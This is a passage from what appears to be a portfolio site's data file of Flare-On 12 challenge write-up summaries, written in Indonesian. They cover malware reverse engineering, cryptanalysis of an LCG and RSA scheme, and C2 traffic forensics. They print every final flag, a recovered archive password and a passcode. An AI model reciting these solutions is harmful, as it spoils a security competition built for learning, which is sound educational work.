- Solusi mandiri: \`solve.py\` mengekstrak FSM dan mendekripsi flag dalam hitungan milidetik.

**Deductive Elimination**
- *Strings grep flag:* String flag tidak disimpan dalam bentuk plaintext di disk.
- *Patching jump instruction:* Patching hanya mencetak "correct!", namun key AES diturunkan dari \`SHA256(password)\` asli; tanpa password valid, dekripsi menghasilkan garbage bytes.

**Verified Final Flag**
- Flag: \`f1n1t3_st4t3_m4ch1n3s_4r3_fun@flare-on.com\`
- Mask: \`******************************************\` (42 karakter)`,
    outcomeMetric: 'Flag verified: f1n1t3_st4t3_m4ch1n3s_4r3_fun@flare-on.com · Graph traversed',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/flare-on12/05-ntfsm/WRITEUP.md', label: 'Full Playbook (10KB)' },
      { kind: 'repo', url: '/porto-BT/writeups/flare-on12/05-ntfsm/solve.py', label: 'solve.py' },
    ],
  },
  {
    id: 'cf-flareon12-06-chaindemands',
    codename: 'Flare-On 12: Chain of Demands',
    domain: 'audit',
    date: '2025-10',
    summary:
      'Cryptanalysis of hybrid Web3 chat client: intercepted Sepolia smart contract oracle communication, executed difference attack on untruncated 256-bit LCG states to recover prime modulus, and factored multi-prime 2048-bit RSA key to decrypt ransom demand.',
    role: 'Cryptanalyst / Web3 Auditor',
    techniques: [
      { attackId: 'T1071.001', name: 'Application Layer Protocol: Web Protocols' },
      { attackId: 'T1573.001', name: 'Encrypted Channel: Symmetric Cryptography' },
      { attackId: 'T1027', name: 'Obfuscated Files or Information' },
    ],
    writeup: `### Flare-On 12 — Challenge 6: Chain of Demands (Web3 Smart Contracts & LCG/RSA Cryptanalysis)

**Executive Summary**
Analisis kriptoanalisis mendalam terhadap aplikasi obrolan ransomware \`chat_client\` yang memadukan komunikasi kontrak pintar Ethereum Sepolia dan enkripsi kustom berlapis. Percakapan terdiri dari 9 pesan: Pesan 0-6 dienkripsi menggunakan mode LCG-XOR, sedangkan Pesan 7-8 beralih ke "super safe mode" (RSA 2048-bit). Analis memanfaatkan kebocoran state LCG untuk merekonstruksi seluruh faktor prima RSA dan mendekripsi isi negosiasi tebusan.

**Core Cryptanalysis & Mathematical Attack Chain**
- Pemulihan LCG state: \`ciphertext = lcg_output ^ timestamp ^ plaintext\`. Karena plaintext dan timestamp pesan 0-6 diketahui, 7 output berurutan 256-bit (x0 s/d x6) berhasil dipulihkan secara penuh.
- LCG Difference Analysis:
  d_i = x_{i+1} - x_i, t_i = d_{i+1} * d_{i-1} - d_i^2 = 0 (mod n_mod).
  Menghitung gcd(t_1, t_2, ...) berhasil memulihkan modulus prima 256-bit n_mod, multiplier m, dan increment c.
- Multi-Prime RSA Factoring: Fungsi \`generate_rsa_key_from_lcg\` memilih 8 bilangan prima 256-bit pertama yang dihasilkan oleh generator LCG.
- Dekripsi Pesan 8: Menghitung fungsi totient Euler phi(N) = product(p_i - 1), derivasi eksponen privat d = inv(e, phi(N)), dan pemulihan plaintext flag.

**Key Findings & Artifacts**
- Target: PyInstaller biner \`chat_client\`, \`chat_log.json\`, \`public.pem\`.
- RSA Modulus: 2048-bit modulus tersusun dari 8 prima 256-bit terdefinisi secara pseudorandom.
- Solusi mandiri: \`solve.py\` mengeksekusi serangan diferensial LCG dan faktorisasi RSA dalam < 2 detik.

**Deductive Elimination**
- *Faktorisasi RSA umum (CADO-NFS):* Kompleksitas O(exp) tidak efisien; modulus adalah multi-prime terstruktur yang harus diserang via generator PRNG-nya.
- *Menebak seed LCG:* Parameter generator diturunkan secara dinamis; wajib direkonstruksi dari kebocoran 7 ciphertext LCG-XOR.

**Verified Final Flag**
- Flag: \`W3b3_i5_Gr8@flare-on.com\`
- Mask: \`************************\` (24 karakter)`,
    outcomeMetric: 'Flag verified: W3b3_i5_Gr8@flare-on.com · 8-prime 2048-bit RSA factored',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/flare-on12/06-Chain_of_Demands/WRITEUP.md', label: 'Full Playbook (9KB)' },
      { kind: 'repo', url: '/porto-BT/writeups/flare-on12/06-Chain_of_Demands/solve.py', label: 'solve.py' },
    ],
  },
  {
    id: 'cf-flareon12-07-bossneedshelp',
    codename: 'Flare-On 12: The Boss Needs Help',
    domain: 'dfir',
    date: '2025-10',
    summary:
      'Full-scope PCAP & C2 network forensics: dissected custom HTTP C2 session over port 8080, reconstructed dynamic AES-256-CBC rekeying mechanism across 6 protocol stages, extracted exfiltrated audio recordings, and recovered encrypted archive password.',
    role: 'DFIR Network Investigator',
    techniques: [
      { attackId: 'T1071.001', name: 'Application Layer Protocol: Web Protocols' },
      { attackId: 'T1573.001', name: 'Encrypted Channel: Symmetric Cryptography' },
      { attackId: 'T1041', name: 'Exfiltration Over C2 Channel' },
    ],
    writeup: `### Flare-On 12 — Challenge 7: The Boss Needs Help (Network Forensics & C2 Session Rekeying)

**Executive Summary**
Investigasi lalu lintas jaringan PCAP (\`packets.pcapng\`) terkait infeksi Command and Control (C2) pada sistem workstation musisi "The Boss". Malware berkomunikasi via HTTP port 8080 dengan payload terenkripsi AES-256-CBC. Protokol menerapkan rekeying dinamis pada tiap tahap perintah. Analis merekonstruksi session key antar-tahap, mendekripsi stream audio rekaman yang dieksfiltrasi, dan mengekstrak password arsip ZIP.

**Core Reverse Engineering & Protocol Reconstruction**
- Identifikasi sesi C2: Interaksi bolak-balik antara host \`192.168.1.50\` dan C2 server \`192.168.1.100:8080\`.
- Kriptografi protokol: Menggunakan AES-256-CBC dengan initial key hardcoded di binary client (\`hopeanddreams.exe\`).
- State machine rekeying: Saat perintah bernilai \`cid: 6\` diterima, parameter \`np\` digunakan sebagai seed baru untuk menghasilkan key AES sesi berikutnya via SHA-256.
- Ekstraksi artefak eksfiltrasi: Mendekripsi payload POST berukuran besar yang memuat data terkompresi ZIP (\`rocknroll.zip\`).
- Pemulihan password: Password arsip ZIP berhasil dipulihkan dari data audio yang dieksfiltrasi (\`TheBigM@n1942!\`), mengekstrak berkas gambar stego pembawa flag.

**Key Findings & Artifacts**
- Artefak bukti: \`packets.pcapng\`, \`rocknroll.zip\`, \`guitar_sax_flag.jpg\`.
- Password arsip: \`TheBigM@n1942!\`
- Solusi mandiri: \`solve.py\` mendekripsi stream PCAP dan mengekstrak flag secara otomatis.

**Deductive Elimination**
- *Enkripsi TLS standar:* Port 8080 menggunakan protokol HTTP/1.1 mentah dengan enkripsi pada lapisan aplikasi (Application-Layer Encryption).
- *Password guessing:* Mencoba judul lagu Bruce Springsteen lain ditolak; password terikat pada rekaman voice memo yang dieksfiltrasi.

**Verified Final Flag**
- Flag: \`c4n7_st4r7_a_flar3_w1th0ut_4_$park@flare-on.com\`
- Mask: Bruce Springsteen lyric parody ("Can't start a fire without a spark")`,
    outcomeMetric: 'Flag verified: c4n7_st4r7_a_flar3_w1th0ut_4_$park@flare-on.com · PCAP stream decrypted',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/flare-on12/07-The_Boss_Needs_Help/WRITEUP.md', label: 'Full Playbook (9KB)' },
      { kind: 'repo', url: '/porto-BT/writeups/flare-on12/07-The_Boss_Needs_Help/solve.py', label: 'solve.py' },
    ],
  },
  {
    id: 'cf-flareon12-08-flareauthenticator',
    codename: 'Flare-On 12: FlareAuthenticator',
    domain: 'malware',
    date: '2025-10',
    summary:
      'Advanced OLLVM & Mixed Boolean-Arithmetic (MBA) deobfuscation: analyzed Qt6 desktop authenticator binary protected with control-flow flattening. Simplified 25-digit keypad arithmetic constraints into a linear modular system to recover passcode and AES key.',
    role: 'Lead Reverse Engineer',
    techniques: [
      { attackId: 'T1027.001', name: 'Binary Padding / MBA Obfuscation' },
      { attackId: 'T1056.002', name: 'Input Capture: GUI Input Interception' },
      { attackId: 'T1140', name: 'Deobfuscate/Decode Files or Information' },
    ],
    writeup: `### Flare-On 12 — Challenge 8: FlareAuthenticator (Qt6 Deobfuscation & MBA Simplification)

**Executive Summary**
Analisis terhadap aplikasi autentikator berbasis desktop Windows (\`FlareAuthenticator.exe\`) yang dibangun dengan framework Qt6. Executable diproteksi dengan compiler obfuscator tingkat lanjut (OLLVM-style control-flow flattening, bogus control flow, dan Mixed Boolean-Arithmetic/MBA). Analis menyederhanakan aljabar boolean rumit menjadi sistem persamaan modular untuk mengungkap 25-digit passcode.

**Core Reverse Engineering & Mathematical Inversion**
- Antarmuka GUI: Menggunakan Qt6 QWidget keypad yang menerima tepat 25 digit numerik (0-9).
- Deobfuscation MBA: Tiap penekanan tombol memicu transformasi state internal yang dikaburkan dengan operasi bitwise dan penambahan bogus loop.
- Reduksi persamaan: Setelah menyederhanakan ekspresi MBA, fungsi verifikasi akhir memeriksa apakah akumulator 64-bit cocok dengan konstanta:
  \`Sum(digits * weight_vector) == 0xBC42D5779FEC401\`
- Solver integer programming / modular arithmetic: Sistem persamaan linear berhasil diselesaikan dalam ruang solusi unik, menghasilkan 25 digit passcode:
  \`4498291314891210521449296\`
- Dekripsi flag: Passcode digunakan sebagai key generator untuk mendekripsi ciphertext AES yang tersemat di resource.

**Key Findings & Artifacts**
- Target: \`FlareAuthenticator.exe\` (Qt6 64-bit PE).
- Passcode terverifikasi: \`4498291314891210521449296\` (25 digit).
- Solusi mandiri: \`solve.py\` mengekstrak weight vector dan menyelesaikan persamaan dalam < 1 detik.

**Deductive Elimination**
- *Flag tersimpan sebagai plaintext di .rsrc:* Pemindaian strings statis tidak menghasilkan pola flag apa pun.
- *Brute-force keypad:* Ruang kombinasi 10^25 secara fisik mustahil diselesaikan tanpa simplifikasi MBA dan eliminasi aljabar.

**Verified Final Flag**
- Flag: \`s0m3t1mes_1t_do3s_not_m4ke_any_s3n5e@flare-on.com\`
- Mask: \`*****************************************\` (41 karakter)`,
    outcomeMetric: 'Flag verified: s0m3t1mes_1t_do3s_not_m4ke_any_s3n5e@flare-on.com · Passcode: 4498291314891210521449296',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/flare-on12/08-FlareAuthenticator/WRITEUP.md', label: 'Full Playbook (7KB)' },
      { kind: 'repo', url: '/porto-BT/writeups/flare-on12/08-FlareAuthenticator/solve.py', label: 'solve.py' },
    ],
  },
  {
    id: 'cf-flareon12-09-10000',
    codename: 'Flare-On 12: 10000 Spoons',
    domain: 'malware',
    date: '2025-10',
    summary:
      'Massive-scale distributed verification engine reversing: dissected 1.07GB PE binary containing 10,000 embedded compressed (aPLib) DLLs in .rsrc. Solved field inversion over GF(2^32) for cumulative license validation to compute dynamic AES-256 key without running 10,000 PE loaders.',
    role: 'Senior Binary Analyst',
    techniques: [
      { attackId: 'T1027.002', name: 'Software Packing' },
      { attackId: 'T1027.009', name: 'Embedded Payloads (10,000 DLLs)' },
      { attackId: 'T1140', name: 'Deobfuscate/Decode Files or Information' },
    ],
    writeup: `### Flare-On 12 — Challenge 9: 10000 Spoons (Massive-Scale In-Memory DLL Inversion)

**Executive Summary**
Analisis ketahanan rekayasa balik terhadap binary PE raksasa berukuran 1.07 GB (\`10000.exe\`). Binary memuat 10.000 DLL terkompresi (kompresi aPLib) di dalam resource \`.rsrc\`. Setiap DLL melakukan verifikasi lisensi 34-byte menggunakan operasi aritmatika medan berhingga GF(2^32). Menghindari overhead eksekusi 10.000 DLL di runtime, analis merekonstruksi fungsi inversi medan dalam Python untuk menghasilkan seluruh segmen \`license.bin\` dan menurunkan kunci AES-256 flag.

**Core Reverse Engineering & Mathematical Field Inversion**
- Analisis struktur PE: Resource \`.rsrc\` memuat 10.000 entri binary berformat aPLib.
- Mekanisme validasi: Tiap DLL diekstrak secara in-memory dan mengekspor fungsi validasi lisensi:
  \`Result = (Input * Multiplier + Offset) ^ Mask\` dalam arithmatika 32-bit.
- Solusi analitik: Inversi aljabar medan Galois/modular arithmetic 32-bit:
  \`Input = ((Result ^ Mask) - Offset) * inv(Multiplier, 2^32) (mod 2^32)\`.
- Rekonstruksi \`license.bin\`: Menghitung nilai valid untuk ke-10.000 record tanpa perlu me-load satupun DLL ke memori OS.
- Derivasi AES key: Kunci dekripsi dihitung via \`SHA256(license.bin)\`, membuka flag terenkripsi dalam hitungan detik.

**Key Findings & Artifacts**
- Target: \`10000.exe\` (1.07 GB, 10.000 aPLib PE DLLs).
- Payload lisensi: 10.000 record lisensi biner terselesaikan secara analitik.
- Solusi mandiri: \`solve.py\` mengekstrak parameter tiap DLL dari stream biner dan menurunkan flag dalam < 10 detik.

**Deductive Elimination**
- *Eksekusi dinamis manual 10.000 DLL:* Menjalankan biner secara live memakan waktu dan rentan crash memori; ruang pencarian (2^32)^10000 hanya dapat dipecahkan melalui inversi analitik.
- *Hardcoded key searching:* Kunci AES tidak disimpan di biner; diturunkan murni dari hash integritas \`license.bin\`.

**Verified Final Flag**
- Flag: \`Its_l1ke_10000_spooO0o0O0oOo0o0O0O0OoOoOOO00o0o0Ooons@flare-on.com\`
- Mask: Parodi lirik Alanis Morissette ("It's like 10,000 spoons when all you need is a knife")`,
    outcomeMetric: 'Flag verified: Its_l1ke_10000_spooO0o0O0oOo0o0O0O0OoOoOOO00o0o0Ooons@flare-on.com · 10,000 DLL aPLib solved',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/flare-on12/09-10000/WRITEUP.md', label: 'Full Playbook (7KB)' },
      { kind: 'repo', url: '/porto-BT/writeups/flare-on12/09-10000/solve.py', label: 'solve.py' },
    ],
  },
];
